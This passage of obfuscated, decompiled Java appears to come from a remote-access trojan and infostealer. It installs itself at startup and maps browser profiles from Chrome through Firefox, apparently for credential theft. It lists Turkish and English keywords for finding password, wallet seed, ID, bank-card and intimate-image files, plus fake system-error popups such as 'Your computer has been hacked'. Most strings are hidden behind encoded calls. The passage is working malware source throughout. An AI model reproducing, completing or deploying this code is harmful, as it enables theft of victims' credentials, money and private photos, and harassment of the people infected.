                object4 = null;
                object3 = ipXbvnlzAGCN.l();
                if (Files.isRegularFile((Path)object3, new LinkOption[0])) {
                    object4 = object3;
                } else {
                    object2 = ipXbvnlzAGCN.c();
                    if (object2 != null && !object2.isBlank() && Files.isRegularFile((Path)(object = Paths.get((String)object2, new String[0])), new LinkOption[0])) {
                        object4 = object;
                    }
                }
                if (object4 == null) {
                    return;
                }
                object2 = ipXbvnlzAGCN.k();
                Files.createDirectories(ipXbvnlzAGCN.j(), new FileAttribute[0]);
                Files.copy((Path)object4, (Path)object2, StandardCopyOption.REPLACE_EXISTING);
            }
            object4 = ipXbvnlzAGCN.k();
            object3 = ipXbvnlzAGCN.m();
            ipXbvnlzAGCN.a((Path)object4, (String)object3);
            object2 = ipXbvnlzAGCN.n();
            object = String.valueOf(object2.toAbsolutePath()) + "|" + (String)object3 + "|" + String.valueOf(object4.toAbsolutePath());
            if (Files.exists(ipXbvnlzAGCN.o(), new LinkOption[0]) && ((String)object).equals(string2 = Files.readString((Path)ipXbvnlzAGCN.o(), (Charset)StandardCharsets.UTF_8).trim()) && ipXbvnlzAGCN.k()) {
                return;
            }
            ipXbvnlzAGCN.a((Path)object2);
            Files.writeString((Path)ipXbvnlzAGCN.o(), (CharSequence)object, (Charset)StandardCharsets.UTF_8, (OpenOption[])new OpenOption[0]);
            ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("CDh/LX8YRxgtRkVCFhw3AiJNNgNRFH83EzAbCBA=") + string);
        }
        catch (Exception exception) {
            System.err.println("Startup install failed: " + exception.getMessage());
        }
    }

    private static  void l(String string, String string2) {
        ipXbvnlzAGCN.h(string, string2);
    }

    private static  void m(String string, String string2) {
        ipXbvnlzAGCN.g(string, string2);
    }

    private static  void n(String string, String string2) {
        ipXbvnlzAGCN.f(string, string2);
    }

    private static  void o(String string, String string2) {
        ipXbvnlzAGCN.i(string, string2);
    }

    private static  void p(String string, String string2) {
        ipXbvnlzAGCN.e(string, string2);
    }

    private static  void q(String string, String string2) {
        ipXbvnlzAGCN.a(string, string2, "degistir");
    }

    private static  void r(String string, String string2) {
        ipXbvnlzAGCN.a(string, string2, "sifre");
    }

    private static  void b(String string, k k2) {
        ipXbvnlzAGCN.a(string, k2);
    }

    private static  void s(String string, String string2) {
        ipXbvnlzAGCN.d(string, string2);
    }

    private static  void t(String string, String string2) {
        ipXbvnlzAGCN.j(string, string2);
    }

    static {
        a = new ArrayList();
        a = new HashSet();
        b = false;
        c = false;
        a = new Object();
        b = new Object();
        a = null;
        b = null;
        d = false;
        e = false;
        b = null;
        f = false;
        c = null;
        b = Collections.synchronizedList(new ArrayList());
        n = null;
        o = null;
        p = null;
        g = false;
        h = false;
        b = 6000L;
        b = Collections.synchronizedSet(new HashSet());
        b = null;
        a = null;
        a = null;
        q = null;
        r = null;
        s = null;
        t = null;
        u = null;
        i = false;
        c = Paths.get("logs", new String[0]);
        v = ipXbvnlzAGCN.f("EUQFM2kOAU1uc3MKAmlvXWplEk53QRkKcE1mAQYEA24bKRRjakMANG5/ADgdCgEEBGhuLRFiZTN1QG1zB05nBQ==");
        w = ipXbvnlzAGCN.f("Fk4MNmx8d04ZBnUDcB5sXGFlYk4HQGsPcEttBwgCAm1oVmJkYTMFNGgOdjhoBAcCcmtpKWUSazMESGh5Ck9pAg==");
        x = ipXbvnlzAGCN.f("EDRySB56cDwcBwYEBmoaV2cQZEIBQh0KAjhtdgAEBxxoXBMTajINQG18Bz8dAHZxcGphLRMVEUABM2xyAUpmAg==");
        y = ipXbvnlzAGCN.f("YUcMMWkPck5uAwRzAmsdWRAVZUQFQWsJd0AbcwMLARphXGtgFzJyNRsJdU1qCggDB2hhXWRjYzEGM2p7AEhqCg==");
        j = false;
        a = Map.ofEntries((Map.Entry[])new Map.Entry[]{Map.entry((Object)ipXbvnlzAGCN.f("MB9GHzIu"), (Object)"Google"), Map.entry((Object)"edge", (Object)"Edge"), Map.entry((Object)"brave", (Object)"Brave"), Map.entry((Object)"brave-Brave-Browser", (Object)"Brave"), Map.entry((Object)"brave-Brave-Browser-Beta", (Object)"Brave Beta"), Map.entry((Object)"brave-Brave-Browser-Nightly", (Object)"Brave Nightly"), Map.entry((Object)"opera", (Object)"Opera"), Map.entry((Object)ipXbvnlzAGCN.f("PAdRAj4sSw=="), (Object)"Opera GX"), Map.entry((Object)"vivaldi", (Object)"Vivaldi"), Map.entry((Object)"chromium", (Object)"Chromium"), Map.entry((Object)"yandex", (Object)"Yandex"), Map.entry((Object)ipXbvnlzAGCN.f("NR5GFTkkSw=="), (Object)ipXbvnlzAGCN.f("FR5GFTkkSw==")), Map.entry((Object)"waterfox", (Object)"Waterfox"), Map.entry((Object)"zen", (Object)"Zen")});
        b = Map.ofEntries((Map.Entry[])new Map.Entry[]{Map.entry((Object)ipXbvnlzAGCN.f("MB9GHzIu"), (Object)ipXbvnlzAGCN.f("EB9GHzIu")), Map.entry((Object)"edge", (Object)"Edge"), Map.entry((Object)"brave", (Object)"Brave"), Map.entry((Object)"brave-Brave-Browser", (Object)"Brave"), Map.entry((Object)"brave-Brave-Browser-Beta", (Object)"Brave Beta"), Map.entry((Object)"brave-Brave-Browser-Nightly", (Object)"Brave Nightly"), Map.entry((Object)"opera", (Object)"Opera"), Map.entry((Object)ipXbvnlzAGCN.f("PAdRAj4sSw=="), (Object)"Opera GX"), Map.entry((Object)"vivaldi", (Object)"Vivaldi"), Map.entry((Object)"chromium", (Object)"Chromium"), Map.entry((Object)"yandex", (Object)"Yandex"), Map.entry((Object)ipXbvnlzAGCN.f("NR5GFTkkSw=="), (Object)ipXbvnlzAGCN.f("FR5GFTkkSw==")), Map.entry((Object)"waterfox", (Object)"Waterfox"), Map.entry((Object)"zen", (Object)"Zen")});
        c = List.of((Object[])new String[]{ipXbvnlzAGCN.f("IxZHAygkQR0="), ipXbvnlzAGCN.f("IxZHAygkQR0s"), "backup", "backups", ipXbvnlzAGCN.f("JxhfFTE="), ipXbvnlzAGCN.f("JxhfFTE4"), "important", "secret", "account", "accounts", "key", "keys", "wallet", ipXbvnlzAGCN.f("PxhTGTE="), "note", "seed", "recovery"});
        d = List.of((Object[])new String[]{ipXbvnlzAGCN.f("IxZHAygkQR0="), ipXbvnlzAGCN.f("IxZHAygkQR0s"), "kimlik", "id", "idcard", "id-card", "idcard", "passport", "pasaport", "kredi", "kart", "card", "credit", "bank", "banka", "iban", "swift", "wallet", "cuzdan", ipXbvnlzAGCN.f("JxhfFTE="), "secret", "important", "onemli", "account", "hesap", ipXbvnlzAGCN.f("PxhTGTE="), "giris", "key", "anahtar", "seed", "recovery", "kurtarma", "backup", "yedek", "ozel", "gizli", "private", "nudes", "onlyfans"});
        e = List.of((Object)"screenshot", (Object)"ekran", (Object)"thumbnail", (Object)"icon", (Object)"cache");
        c = Set.of((Object)".jpg", (Object)".jpeg", (Object)".png", (Object)".gif", (Object)".bmp", (Object)".webp");
        k = false;
        l = false;
        z = null;
        a = ThreadLocal.withInitial(() -> new ByteArrayOutputStream(262144));
        c = new Object();
        a = new ConcurrentHashMap();
        m = false;
        r = 0;
        d = null;
        a = new String[]{"Windows Security", "System Warning", "Critical Error", "Microsoft Windows", ipXbvnlzAGCN.f("BB5aFDA8QFkbV1ZXWDs9HQ=="), "Windows Update", "System 32", "Runtime Error", "Fatal Exception", "BlueScreen Simulator", "Antivirus", ipXbvnlzAGCN.f("Fx5HEzA5Vw=="), "Steam", "NVIDIA", "Adobe"};
        b = new String[]{"A virus has been detected on your computer!\nPlease reformat immediately.", "Your system files are corrupted.\nRecovery mode is starting...", "RAM is full. Please take a short break.", "CPU temperature is 99C! The fan may not be working.", "Hard disk is full. 0 bytes of free space.", ipXbvnlzAGCN.f("ChhBAn8cWhc7XUdBFjMxDDdPIBIUGD44ExwnQllAUzt2ZQJNNhZHFX85Vhc6RRBLWSoqTyFUMQRXAjY7RxAwXB4="), ipXbvnlzAGCN.f("EhtYUCYkRgt/VFleUyx4BzNXNldWFTolExwxUUJLRis9C3wrAxZNUG9lBlkdZnMIFj07XiNMOgVdEzY5WldxHA=="), "An internet outage has been detected. Restart your modem.", "The graphics card driver is wrong. A black screen is approaching.", "The system will restart in 5 seconds.", "Your keyboard is broken. Buy a new one.", "The mouse is not working. Try a backup battery.", ipXbvnlzAGCN.f("ChhBAn8PWgo8XUJWFj47DD1UPQMUGD44Exs6V14SVD42ATdFfVd3HzE/UhorEkNHRi83HSYBJxgUES87VhgzHA=="), "Your Steam library is empty. Buy some games.", "Your Microsoft 365 license has been revoked.", "A free upgrade to Windows 11 is ready!", "Your computer has been hacked. Your IP address is: 127.0.0.1", "Your webcam was opened without permission. The cover has been closed.", "Your microphone may be listening. It has been muted.", ipXbvnlzAGCN.f("ChhBAn87UgosRV9AUix4GDdTNldXAj4oWBw7EllcFm92XHJSNhRbHjs4HVkcWl9dRTp4DnJSJwVbHjguQVkwXFUc"), "This computer has been on for 30 days. Let it rest a bit.", "The system is tired. Please make some tea for your PC.", "Artificial intelligence has taken over your computer.\nResistance is futile.", ipXbvnlzAGCN.f("EE1oJzYlVxYoQWxhTywsCj8SYVddA38pVhAxVRBWUzM9GzdFfVkaUA8nVhgsVxBFVzYsQQ=="), "BIOS update successful. The computer may now turn itself on and off.", "Your fan has shut itself down.", "Your computer is very slow. Go back to 1998.", "RAM is 2 GB. Please upgrade to 32 GB.", "Your screen resolution has been set to 640x480.", "If you close this window, 10 more will open."};
        b = Pattern.compile("(?i)(https?://[^\\s<>\"]+|www\\.[^\\s<>\"]+)");
        HashMap hashMap = new LinkedHashMap<String, String>();
        hashMap.put(ipXbvnlzAGCN.f("Nx5HEzA5V1c6SlU="), ipXbvnlzAGCN.f("Fx5HEzA5Vw=="));
        hashMap.put(ipXbvnlzAGCN.f("Nx5HEzA5VwkrUB5XTjo="), ipXbvnlzAGCN.f("Fx5HEzA5V1kPZnI="));
        hashMap.put(ipXbvnlzAGCN.f("Nx5HEzA5Vxo+XFFAT3E9Fzc="), ipXbvnlzAGCN.f("Fx5HEzA5V1kcU15TRCY="));
        hashMap.put(ipXbvnlzAGCN.f("Nx5HEzA5Vx06RFVeWS81CjxVfRJMFQ=="), ipXbvnlzAGCN.f("Fx5HEzA5V1kbV0ZXWjAoAjdPJw=="));
        hashMap.put(ipXbvnlzAGCN.f("JxJYFTg5UhRxV0hX"), "Telegram");
        hashMap.put(ipXbvnlzAGCN.f("JB9VBCwqQwlxV0hX"), "WhatsApp");
        hashMap.put(ipXbvnlzAGCN.f("IB5THj4nHRwnVw=="), "Signal");
        hashMap.put(ipXbvnlzAGCN.f("IBxNADplVgE6"), "Skype");
        hashMap.put(ipXbvnlzAGCN.f("IBtVEzRlVgE6"), "Slack");
        hashMap.put(ipXbvnlzAGCN.f("KRhbHXEuSxw="), "Zoom");
        hashMap.put(ipXbvnlzAGCN.f("PgQZBDoqXgpxV0hX"), "Microsoft Teams");
        hashMap.put(ipXbvnlzAGCN.f("JxJVHSxlVgE6"), "Microsoft Teams");
        hashMap.put(ipXbvnlzAGCN.f("MB9GHzIuHRwnVw=="), ipXbvnlzAGCN.f("FBhbFzMuEzo3QF9fUw=="));
        hashMap.put(ipXbvnlzAGCN.f("PgRRFDguHRwnVw=="), "Microsoft Edge");
        hashMap.put(ipXbvnlzAGCN.f("NR5GFTkkS1c6SlU="), "Mozilla Firefox");
        hashMap.put(ipXbvnlzAGCN.f("PAdRAj5lVgE6"), "Opera");
        hashMap.put(ipXbvnlzAGCN.f("MQVVBjplVgE6"), "Brave Browser");
        hashMap.put(ipXbvnlzAGCN.f("JR5CETMvWlc6SlU="), "Vivaldi");
        hashMap.put(ipXbvnlzAGCN.f("JxhGXjozVg=="), "Tor Browser");
        hashMap.put(ipXbvnlzAGCN.f("IANRETJlVgE6"), "Steam");
        hashMap.put(ipXbvnlzAGCN.f("IANRETI8Vhs3V1xCUy12CipE"), "Steam Web Helper");
        hashMap.put(ipXbvnlzAGCN.f("NgddEzgqXhwsXlFHWDwwCiAPNg9R"), "Epic Games Launcher");
        hashMap.put(ipXbvnlzAGCN.f("MRZABDMuHRc6Rh5XTjo="), "Battle.net");
        hashMap.put(ipXbvnlzAGCN.f("NhZQFSwgRxYvHFVKUw=="), "EA App");
        hashMap.put(ipXbvnlzAGCN.f("IR5bBDwnWhwxRkNXRCkxDDdSfRJMFQ=="), "Riot Client");
        hashMap.put(ipXbvnlzAGCN.f("PxJVFyouUBU2V15GGDogCg=="), "League of Legends Client");
        hashMap.put(ipXbvnlzAGCN.f("PxJVFyouExY5ElxXUTo2CyEPNg9R"), "League of Legends");
        hashMap.put(ipXbvnlzAGCN.f("JRZYHy0qXQ1xV0hX"), "VALORANT");
        hashMap.put(ipXbvnlzAGCN.f("JRZYHy0qXQ1yRVlcAGt1HDpIIwddHjhlVgE6"), "VALORANT");
        hashMap.put(ipXbvnlzAGCN.f("Ph5aFTw5Uh8rHFVKUw=="), "Minecraft");
        hashMap.put(ipXbvnlzAGCN.f("Ph5aFTw5Uh8rXlFHWDwwCiAPNg9R"), "Minecraft Launcher");
        hashMap.put(ipXbvnlzAGCN.f("Ph5aFTw5Uh8rHFRHWDg9ADxSfRJMFQ=="), "Minecraft Dungeons");
        hashMap.put(ipXbvnlzAGCN.f("Ph5aFTw5Uh8rXlVVUzE8HHxEKxI="), "Minecraft Legends");
        hashMap.put(ipXbvnlzAGCN.f("PwJaES0oXxA6XEQcUyc9"), "Lunar Client");
        hashMap.put(ipXbvnlzAGCN.f("MRZQHDYkXRozW1VcQnE9Fzc="), "Badlion Client");
        hashMap.put(ipXbvnlzAGCN.f("IwVdAzIqXxgqXFNaUy12CipE"), "Prism Launcher");
        hashMap.put(ipXbvnlzAGCN.f("PgJYBDYmUFc6SlU="), "MultiMC");
        hashMap.put(ipXbvnlzAGCN.f("MgNYESolUBE6QB5XTjo="), "ATLauncher");
        hashMap.put(ipXbvnlzAGCN.f("NBNYESolUBE6QB5XTjo="), "GDLauncher");
        hashMap.put(ipXbvnlzAGCN.f("MAJGAzotXAs4Vx5XTjo="), "CurseForge");
        hashMap.put(ipXbvnlzAGCN.f("PAFRAigkXx9xV0hX"), "Overwolf");
        hashMap.put(ipXbvnlzAGCN.f("IRhWHDAzQxU+S1VAVDosDnxEKxI="), "Roblox Player");
        hashMap.put(ipXbvnlzAGCN.f("IRhWHDAzQxU+S1VAGDogCg=="), "Roblox Player");
        hashMap.put(ipXbvnlzAGCN.f("IRhWHDAzQA0qVlldGDogCg=="), "Roblox Studio");
        hashMap.put(ipXbvnlzAGCN.f("IRhWHDAzQA0qVlldVDosDnxEKxI="), "Roblox Studio");
        hashMap.put(ipXbvnlzAGCN.f("NBJaAzciXRAyQlFRQnE9Fzc="), "Genshin Impact");
        hashMap.put(ipXbvnlzAGCN.f("OxhaGz4iQA0+QEJTXzN2CipE"), "Honkai: Star Rail");
        hashMap.put(ipXbvnlzAGCN.f("KRJaHDo4QAMwXFVIUy03QTdZNg=="), "Zenless Zone Zero");
        hashMap.put(ipXbvnlzAGCN.f("NRhGBDEiRxxxV0hX"), "Fortnite");
        hashMap.put(ipXbvnlzAGCN.f("NRhGBDEiRxw8XllXWCt1GDtPZUMZAzciQwk2XFccUyc9"), "Fortnite");
        hashMap.put(ipXbvnlzAGCN.f("MgdRCAAnVh46XFRBGDogCg=="), "Apex Legends");
        hashMap.put(ipXbvnlzAGCN.f("MgdRCDMuVBwxVkMcUyc9"), "Apex Legends");
        hashMap.put(ipXbvnlzAGCN.f("IUJVADozHRwnVw=="), "Apex Legends");
        hashMap.put(ipXbvnlzAGCN.f("MBhQXjozVg=="), "Call of Duty");
        hashMap.put(ipXbvnlzAGCN.f("PhhQFS0lRBgtVFFAU3E9Fzc="), "Call of Duty: Modern Warfare");
        hashMap.put(ipXbvnlzAGCN.f("PgBdGXEuSxw="), "Call of Duty: Modern Warfare II");
        hashMap.put(ipXbvnlzAGCN.f("PAFRAigqRxo3HFVKUw=="), "Overwatch");
        hashMap.put(ipXbvnlzAGCN.f("PAFRAigqRxo3AB5XTjo="), "Overwatch 2");
        hashMap.put(ipXbvnlzAGCN.f("MAQGXjozVg=="), "Counter-Strike 2");
        hashMap.put(ipXbvnlzAGCN.f("MARTH3EuSxw="), "Counter-Strike: Global Offensive");
        hashMap.put(ipXbvnlzAGCN.f("NANVRXEuSxw="), "Grand Theft Auto V");
        hashMap.put(ipXbvnlzAGCN.f("NANVRnEuSxw="), "Grand Theft Auto VI");
        hashMap.put(ipXbvnlzAGCN.f("NANVBjMqRhc8WlVAGDogCg=="), "GTA V Launcher");
        hashMap.put(ipXbvnlzAGCN.f("NR5CFTJlVgE6"), "FiveM");
        hashMap.put(ipXbvnlzAGCN.f("NR5CFTF5HRwnVw=="), "FiveM");
        hashMap.put(ipXbvnlzAGCN.f("IRNGQnEuSxw="), "Red Dead Redemption 2");
        hashMap.put(ipXbvnlzAGCN.f("IRhXGzo/Xxw+VUVXGDogCg=="), "Rocket League");
        hashMap.put(ipXbvnlzAGCN.f("IwJWF3EuSxw="), "PUBG: Battlegrounds");
        hashMap.put(ipXbvnlzAGCN.f("JwRYFz4mVlc6SlU="), "PUBG: Battlegrounds");
        hashMap.put(ipXbvnlzAGCN.f("MhpbHjg+QFc6SlU="), "Among Us");
        hashMap.put(ipXbvnlzAGCN.f("NRZYHDg+SgpxV0hX"), "Fall Guys");
        hashMap.put(ipXbvnlzAGCN.f("NRZYHDg+SgoAUVxbUzEsQTdZNg=="), "Fall Guys");
        hashMap.put(ipXbvnlzAGCN.f("NhtQFTE5Whc4HFVKUw=="), "Elden Ring");
        hashMap.put(ipXbvnlzAGCN.f("NxZGGywkRhUsW1lbGDogCg=="), "Dark Souls III");
        hashMap.put(ipXbvnlzAGCN.f("IBJfGS0kHRwnVw=="), ipXbvnlzAGCN.f("ABJfGS0kCVkMWlFWWSgrTxZINldgBzYoVg=="));
        hashMap.put(ipXbvnlzAGCN.f("JB5AEzcuQUpxV0hX"), "The Witcher 3");
        hashMap.put(ipXbvnlzAGCN.f("MA5WFS07Rhc0AAAFAXE9Fzc="), "Cyberpunk 2077");
        hashMap.put(ipXbvnlzAGCN.f("OxhTBz45RwozV1dTVSZ2CipE"), "Hogwarts Legacy");
        hashMap.put(ipXbvnlzAGCN.f("IxZYBzA5Xx1xV0hX"), "Palworld");
        hashMap.put(ipXbvnlzAGCN.f("IQJHBHEuSxw="), "Rust");
        hashMap.put(ipXbvnlzAGCN.f("NgRXES8uVQswX0RTRDQ3GXxEKxI="), ipXbvnlzAGCN.f("FgRXES8uEx8tXV0SYj4qBD1X"));
        hashMap.put(ipXbvnlzAGCN.f("NxJHBDYlSktxV0hX"), "Destiny 2");
        hashMap.put(ipXbvnlzAGCN.f("OxZYHzYlVRAxW0RXGDogCg=="), "Halo Infinite");
        hashMap.put(ipXbvnlzAGCN.f("NRhGCj4UWxYtW0pdWABtQTdZNg=="), "Forza Horizon 5");
        hashMap.put(ipXbvnlzAGCN.f("NRhGCj4mXA0wQENCWS0sQTdZNg=="), "Forza Motorsport");
        hashMap.put(ipXbvnlzAGCN.f("PRFHGDoqR1c6SlU="), "Need for Speed Heat");
        hashMap.put(ipXbvnlzAGCN.f("IAdbBDYtSlc6SlU="), "Spotify");
        hashMap.put(ipXbvnlzAGCN.f("OgNBHjo4HRwnVw=="), "Apple iTunes");
        hashMap.put(ipXbvnlzAGCN.f("JRtXXjozVg=="), "VLC Media Player");
        hashMap.put(ipXbvnlzAGCN.f("PBVHRmtlVgE6"), "OBS Studio");
        hashMap.put(ipXbvnlzAGCN.f("PBVHXjozVg=="), "OBS Studio");
        hashMap.put(ipXbvnlzAGCN.f("IANGFT4mXxg9QRBdVCx2CipE"), "Streamlabs Desktop");
        hashMap.put(ipXbvnlzAGCN.f("JwBdBDwjQA0qVlldGDogCg=="), "Twitch Studio");
        hashMap.put(ipXbvnlzAGCN.f("MBhQFXEuSxw="), "Visual Studio Code");
        hashMap.put(ipXbvnlzAGCN.f("MAJGAzA5HRwnVw=="), "Cursor");
        hashMap.put(ipXbvnlzAGCN.f("PRhAFS8qV1J0HFVKUw=="), "Notepad++");
        hashMap.put(ipXbvnlzAGCN.f("IAJWHDYmViYrV0hGGDogCg=="), "Sublime Text");
        hashMap.put(ipXbvnlzAGCN.f("OhNREWl/HRwnVw=="), "IntelliJ IDEA");
        hashMap.put(ipXbvnlzAGCN.f("Iw5XGD45Xk9rHFVKUw=="), "PyCharm");
        hashMap.put(ipXbvnlzAGCN.f("JBJWAyskQRRpBh5XTjo="), "WebStorm");
        hashMap.put(ipXbvnlzAGCN.f("Ix9bBDA4WxYvHFVKUw=="), "Adobe Photoshop");
        hashMap.put(ipXbvnlzAGCN.f("OhtYBSw/QRgrXUIcUyc9"), "Adobe Illustrator");
        hashMap.put(ipXbvnlzAGCN.f("IwVRHTYuQRwvQF8cUyc9"), "Adobe Premiere Pro");
        hashMap.put(ipXbvnlzAGCN.f("MhFAFS0tS1c6SlU="), "Adobe After Effects");
        hashMap.put(ipXbvnlzAGCN.f("MRtRHjsuQVc6SlU="), "Blender");
        hashMap.put(ipXbvnlzAGCN.f("PRhAGTAlHRwnVw=="), "Notion");
        hashMap.put(ipXbvnlzAGCN.f("PBVHGTsiUhdxV0hX"), "Obsidian");
        hashMap.put(ipXbvnlzAGCN.f("PAJAHDAkWFc6SlU="), "Microsoft Outlook");
        hashMap.put(ipXbvnlzAGCN.f("Jx9BHjsuQRs2QFQcUyc9"), "Mozilla Thunderbird");
        hashMap.put(ipXbvnlzAGCN.f("JBhGFHEuSxw="), "Microsoft Word");
        hashMap.put(ipXbvnlzAGCN.f("Ng9XFTNlVgE6"), "Microsoft Excel");
        hashMap.put(ipXbvnlzAGCN.f("IxhDFS07XQ1xV0hX"), "Microsoft PowerPoint");
        hashMap.put(ipXbvnlzAGCN.f("PRhQFXEuSxw="), "Node.js");
        hashMap.put(ipXbvnlzAGCN.f("Iw5AGDAlHRwnVw=="), "Python");
        hashMap.put(ipXbvnlzAGCN.f("Iw5AGDAlRFc6SlU="), "Python");
        hashMap.put(ipXbvnlzAGCN.f("ORZCEShlVgE6"), "Java");
        hashMap.put(ipXbvnlzAGCN.f("ORZCEXEuSxw="), "Java");
        c = Collections.unmodifiableMap(hashMap);
        hashMap = new HashMap();
        for (String string : new String[]{ipXbvnlzAGCN.f("Nx5HEzA5V1c6SlU="), ipXbvnlzAGCN.f("Nx5HEzA5VwkrUB5XTjo="), ipXbvnlzAGCN.f("Nx5HEzA5Vxo+XFFAT3E9Fzc="), ipXbvnlzAGCN.f("Nx5HEzA5Vx06RFVeWS81CjxVfRJMFQ=="), ipXbvnlzAGCN.f("JxJYFTg5UhRxV0hX"), ipXbvnlzAGCN.f("JB9VBCwqQwlxV0hX"), ipXbvnlzAGCN.f("IB5THj4nHRwnVw=="), ipXbvnlzAGCN.f("IBxNADplVgE6"), ipXbvnlzAGCN.f("IBtVEzRlVgE6"), ipXbvnlzAGCN.f("KRhbHXEuSxw="), ipXbvnlzAGCN.f("PgQZBDoqXgpxV0hX"), ipXbvnlzAGCN.f("JxJVHSxlVgE6")}) {
            hashMap.put(string, "\ud83d\udcac Communication");
        }
        for (String string : new String[]{ipXbvnlzAGCN.f("MB9GHzIuHRwnVw=="), ipXbvnlzAGCN.f("PgRRFDguHRwnVw=="), ipXbvnlzAGCN.f("NR5GFTkkS1c6SlU="), ipXbvnlzAGCN.f("PAdRAj5lVgE6"), ipXbvnlzAGCN.f("MQVVBjplVgE6"), ipXbvnlzAGCN.f("JR5CETMvWlc6SlU="), ipXbvnlzAGCN.f("JxhGXjozVg==")}) {
            hashMap.put(string, "\ud83c\udf10 Browser");
        }
        for (String string : new String[]{ipXbvnlzAGCN.f("IANRETJlVgE6"), ipXbvnlzAGCN.f("IANRETI8Vhs3V1xCUy12CipE"), ipXbvnlzAGCN.f("NgddEzgqXhwsXlFHWDwwCiAPNg9R"), ipXbvnlzAGCN.f("MRZABDMuHRc6Rh5XTjo="), ipXbvnlzAGCN.f("NhZQFSwgRxYvHFVKUw=="), ipXbvnlzAGCN.f("IR5bBDwnWhwxRkNXRCkxDDdSfRJMFQ=="), ipXbvnlzAGCN.f("PxJVFyouUBU2V15GGDogCg==")}) {
            hashMap.put(string, "\ud83c\udfae Game Platform");
        }
        for (String string : new String[]{ipXbvnlzAGCN.f("PxJVFyouExY5ElxXUTo2CyEPNg9R"), ipXbvnlzAGCN.f("JRZYHy0qXQ1xV0hX"), ipXbvnlzAGCN.f("JRZYHy0qXQ1yRVlcAGt1HDpIIwddHjhlVgE6"), ipXbvnlzAGCN.f("Ph5aFTw5Uh8rHFVKUw=="), ipXbvnlzAGCN.f("Ph5aFTw5Uh8rXlFHWDwwCiAPNg9R"), ipXbvnlzAGCN.f("Ph5aFTw5Uh8rHFRHWDg9ADxSfRJMFQ=="), ipXbvnlzAGCN.f("Ph5aFTw5Uh8rXlVVUzE8HHxEKxI="), ipXbvnlzAGCN.f("PwJaES0oXxA6XEQcUyc9"), ipXbvnlzAGCN.f("MRZQHDYkXRozW1VcQnE9Fzc="), ipXbvnlzAGCN.f("IwVdAzIqXxgqXFNaUy12CipE"), ipXbvnlzAGCN.f("PgJYBDYmUFc6SlU="), ipXbvnlzAGCN.f("MgNYESolUBE6QB5XTjo="), ipXbvnlzAGCN.f("NBNYESolUBE6QB5XTjo="), ipXbvnlzAGCN.f("MAJGAzotXAs4Vx5XTjo="), ipXbvnlzAGCN.f("PAFRAigkXx9xV0hX"), ipXbvnlzAGCN.f("IRhWHDAzQxU+S1VAVDosDnxEKxI="), ipXbvnlzAGCN.f("IRhWHDAzQxU+S1VAGDogCg=="), ipXbvnlzAGCN.f("IRhWHDAzQA0qVlldGDogCg=="), ipXbvnlzAGCN.f("IRhWHDAzQA0qVlldVDosDnxEKxI="), ipXbvnlzAGCN.f("NBJaAzciXRAyQlFRQnE9Fzc="), ipXbvnlzAGCN.f("OxhaGz4iQA0+QEJTXzN2CipE"), ipXbvnlzAGCN.f("KRJaHDo4QAMwXFVIUy03QTdZNg=="), ipXbvnlzAGCN.f("NRhGBDEiRxxxV0hX"), ipXbvnlzAGCN.f("NRhGBDEiRxw8XllXWCt1GDtPZUMZAzciQwk2XFccUyc9"), ipXbvnlzAGCN.f("MgdRCAAnVh46XFRBGDogCg=="), ipXbvnlzAGCN.f("MgdRCDMuVBwxVkMcUyc9"), ipXbvnlzAGCN.f("IUJVADozHRwnVw=="), ipXbvnlzAGCN.f("MBhQXjozVg=="), ipXbvnlzAGCN.f("PhhQFS0lRBgtVFFAU3E9Fzc="), ipXbvnlzAGCN.f("PgBdGXEuSxw="), ipXbvnlzAGCN.f("PAFRAigqRxo3HFVKUw=="), ipXbvnlzAGCN.f("PAFRAigqRxo3AB5XTjo="), ipXbvnlzAGCN.f("MAQGXjozVg=="), ipXbvnlzAGCN.f("MARTH3EuSxw="), ipXbvnlzAGCN.f("NANVRXEuSxw="), ipXbvnlzAGCN.f("NANVRnEuSxw="), ipXbvnlzAGCN.f("NANVBjMqRhc8WlVAGDogCg=="), ipXbvnlzAGCN.f("NR5CFTJlVgE6"), ipXbvnlzAGCN.f("NR5CFTF5HRwnVw=="), ipXbvnlzAGCN.f("IRNGQnEuSxw="), ipXbvnlzAGCN.f("IRhXGzo/Xxw+VUVXGDogCg=="), ipXbvnlzAGCN.f("IwJWF3EuSxw="), ipXbvnlzAGCN.f("JwRYFz4mVlc6SlU="), ipXbvnlzAGCN.f("MhpbHjg+QFc6SlU="), ipXbvnlzAGCN.f("NRZYHDg+SgpxV0hX"), ipXbvnlzAGCN.f("NRZYHDg+SgoAUVxbUzEsQTdZNg=="), ipXbvnlzAGCN.f("NhtQFTE5Whc4HFVKUw=="), ipXbvnlzAGCN.f("NxZGGywkRhUsW1lbGDogCg=="), ipXbvnlzAGCN.f("IBJfGS0kHRwnVw=="), ipXbvnlzAGCN.f("JB5AEzcuQUpxV0hX"), ipXbvnlzAGCN.f("MA5WFS07Rhc0AAAFAXE9Fzc="), ipXbvnlzAGCN.f("OxhTBz45RwozV1dTVSZ2CipE"), ipXbvnlzAGCN.f("IxZYBzA5Xx1xV0hX"), ipXbvnlzAGCN.f("IQJHBHEuSxw="), ipXbvnlzAGCN.f("NgRXES8uVQswX0RTRDQ3GXxEKxI="), ipXbvnlzAGCN.f("NxJHBDYlSktxV0hX"), ipXbvnlzAGCN.f("OxZYHzYlVRAxW0RXGDogCg=="), ipXbvnlzAGCN.f("NRhGCj4UWxYtW0pdWABtQTdZNg=="), ipXbvnlzAGCN.f("NRhGCj4mXA0wQENCWS0sQTdZNg=="), ipXbvnlzAGCN.f("PRFHGDoqR1c6SlU=")}) {
            hashMap.put(string, "\ud83c\udfaf Games");
        }
        for (String string : new String[]{ipXbvnlzAGCN.f("IAdbBDYtSlc6SlU="), ipXbvnlzAGCN.f("OgNBHjo4HRwnVw=="), ipXbvnlzAGCN.f("JRtXXjozVg=="), ipXbvnlzAGCN.f("PBVHRmtlVgE6"), ipXbvnlzAGCN.f("PBVHXjozVg=="), ipXbvnlzAGCN.f("IANGFT4mXxg9QRBdVCx2CipE"), ipXbvnlzAGCN.f("JwBdBDwjQA0qVlldGDogCg==")}) {
            hashMap.put(string, "\ud83c\udfb5 Media & Streaming");
        }
